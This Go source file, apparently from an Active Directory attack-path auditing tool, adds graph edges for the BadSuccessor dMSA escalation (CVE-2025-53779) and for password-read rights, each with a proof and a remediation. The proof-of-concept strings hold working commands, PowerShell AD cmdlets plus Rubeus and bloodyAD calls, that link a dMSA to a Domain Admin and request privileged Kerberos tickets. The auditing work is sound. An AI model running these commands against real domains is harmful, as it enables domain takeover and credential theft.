package graph

import (
	"fmt"
	"strings"

	"github.com/Adarsh-S-R/KeylineAD/internal/dmsa"
	"github.com/Adarsh-S-R/KeylineAD/internal/model"
)

// fdGraphOps are the builder closures the dMSA edge emitter needs.
type fdGraphOps struct {
	node      func(dmsaDN, sam string) string // dMSA node ID (created when missing)
	lookup    func(dn string) string          // node ID of an existing object, "" if none
	principal func(sid, name string) string   // node ID of a principal (created when missing)
	edge      func(src, tgt, kind string, isACL, inherited bool, proof, poc, rem string)
}

// fdEmitDMSAEdges adds, in a deterministic order:
//   - BadSuccessor from each non-Tier-0 principal that can create a dMSA in an OU or rewrite an
//     existing dMSA to the domain, when a Windows Server 2025 DC may lack the CVE-2025-53779 fix
//     and a KDS root key is known to exist (the dMSA can then inherit any account's rights);
//   - BadSuccessor from a dMSA to the privileged account its msDS-ManagedAccountPrecededByLink
//     names, when the link is honoured (two-sided, or any 2025 DC may be unpatched);
//   - ReadGMSAPassword from each principal allowed to retrieve a dMSA's password, and control
//     edges from non-Tier-0 principals that can rewrite a dMSA with an honoured link.
func fdEmitDMSAEdges(data *model.ScanData, domainID, domainFQDN string, ops fdGraphOps) {
	r := dmsa.Analyze(data)
	dom := strings.ToLower(domainFQDN)

	if domainID != "" && r.BadSuccessorPossible() && r.KDS == dmsa.KeyPresent {
		for _, g := range r.Creators {
			src := ops.principal(g.PrincipalSID, g.PrincipalName)
			what := fmt.Sprintf("%s on OU %s lets it create a dMSA there", g.Right, g.ObjectDN)
			poc := fmt.Sprintf("# e.g. from a Windows host as the principal\n"+
				"New-ADServiceAccount -Name kad_dmsa -DNSHostName kad_dmsa.%s -CreateDelegatedServiceAccount -Path '%s'\n"+
				"Set-ADServiceAccount kad_dmsa -Replace @{'msDS-ManagedAccountPrecededByLink'='<Domain Admin DN>';'msDS-DelegatedMSAState'=2}\n"+
				"Rubeus.exe asktgs /targetuser:kad_dmsa$ /service:krbtgt/%s /dmsa /opsec /ptt /nowrap /ticket:<principal TGT>", dom, g.ObjectDN, dom)
			if g.ObjectKind == "dmsa" {
				what = fmt.Sprintf("%s on dMSA %s lets it rewrite the dMSA's migration link", g.Right, g.ObjectDN)
				poc = fmt.Sprintf("Set-ADObject '%s' -Replace @{'msDS-ManagedAccountPrecededByLink'='<Domain Admin DN>';'msDS-DelegatedMSAState'=2}\n"+
					"Rubeus.exe asktgs /targetuser:<dmsa>$ /service:krbtgt/%s /dmsa /opsec /ptt /nowrap /ticket:<TGT of a password reader>", g.ObjectDN, dom)
			}
			proof := fmt.Sprintf("BadSuccessor: %s; a Windows Server 2025 DC is not confirmed patched for CVE-2025-53779 and a KDS root key exists (%s), so the dMSA can inherit any account's privileges", what, r.KDSEvidence)
			ops.edge(src, domainID, "BadSuccessor", true, false, proof, poc,
				"Patch every Windows Server 2025 DC (CVE-2025-53779) and remove the CreateChild/control right from the principal")
		}
	}

	for _, d := range data.DMSAs {
		if len(d.PrincipalsAllowedToRetrieve) == 0 {
			continue
		}
		id := ops.node(d.DN, d.SAMAccountName)
		for _, sid := range d.PrincipalsAllowedToRetrieve {
			ops.edge(ops.principal(sid, ""), id, "ReadGMSAPassword", true, false,
				"msDS-GroupMSAMembership of the dMSA allows password retrieval",
				fmt.Sprintf("bloodyAD get object '%s' --attr msDS-ManagedPassword", d.SAMAccountName),
				"Tighten PrincipalsAllowedToRetrieveManagedPassword on the dMSA")
		}
	}

	for _, l := range r.Links {
		if !l.Effective(r) {
			continue
		}
		tgt := ops.lookup(l.TargetDN)
		if tgt == "" {
			continue
		}
		id := ops.node(l.DMSA.DN, l.DMSA.SAMAccountName)
		how := "two-sided migration link"
		if !l.Mutual {
			how = "one-sided link, honoured by Windows Server 2025 DCs without the CVE-2025-53779 fix"
		}
		ops.edge(id, tgt, "BadSuccessor", false, false,
			fmt.Sprintf("msDS-ManagedAccountPrecededByLink of dMSA %s names %s (%s): the dMSA's tickets carry that account's privileges", l.DMSA.SAMAccountName, l.TargetName, how),
			fmt.Sprintf("Rubeus.exe asktgs /targetuser:%s /service:krbtgt/%s /dmsa /opsec /ptt /nowrap /ticket:<TGT of a password reader>", l.DMSA.SAMAccountName, dom),
			"Delete rogue dMSAs; for a real migration keep the dMSA Tier-0 (password readers and writers)")
		for _, w := range l.Writers {
			kind := ""
			switch w.Right {
			case "GenericAll", "GenericWrite", "WriteDacl", "WriteOwner":
				kind = w.Right
			case "Owner":
				kind = "Owns"
			case "WriteProperty (all attributes)":
				kind = "GenericWrite"
			}
			if kind == "" {
				continue
			}
			ops.edge(ops.principal(w.PrincipalSID, w.PrincipalName), id, kind, true, false,
				fmt.Sprintf("%s on dMSA %s (which carries %s's privileges)", w.Right, l.DMSA.SAMAccountName, l.TargetName),
				fmt.Sprintf("Set-ADServiceAccount %s -PrincipalsAllowedToRetrieveManagedPassword <principal>", strings.TrimSuffix(l.DMSA.SAMAccountName, "$")),
				"Remove the right; only Tier-0 should manage a dMSA that supersedes a privileged account")
		}
	}
}
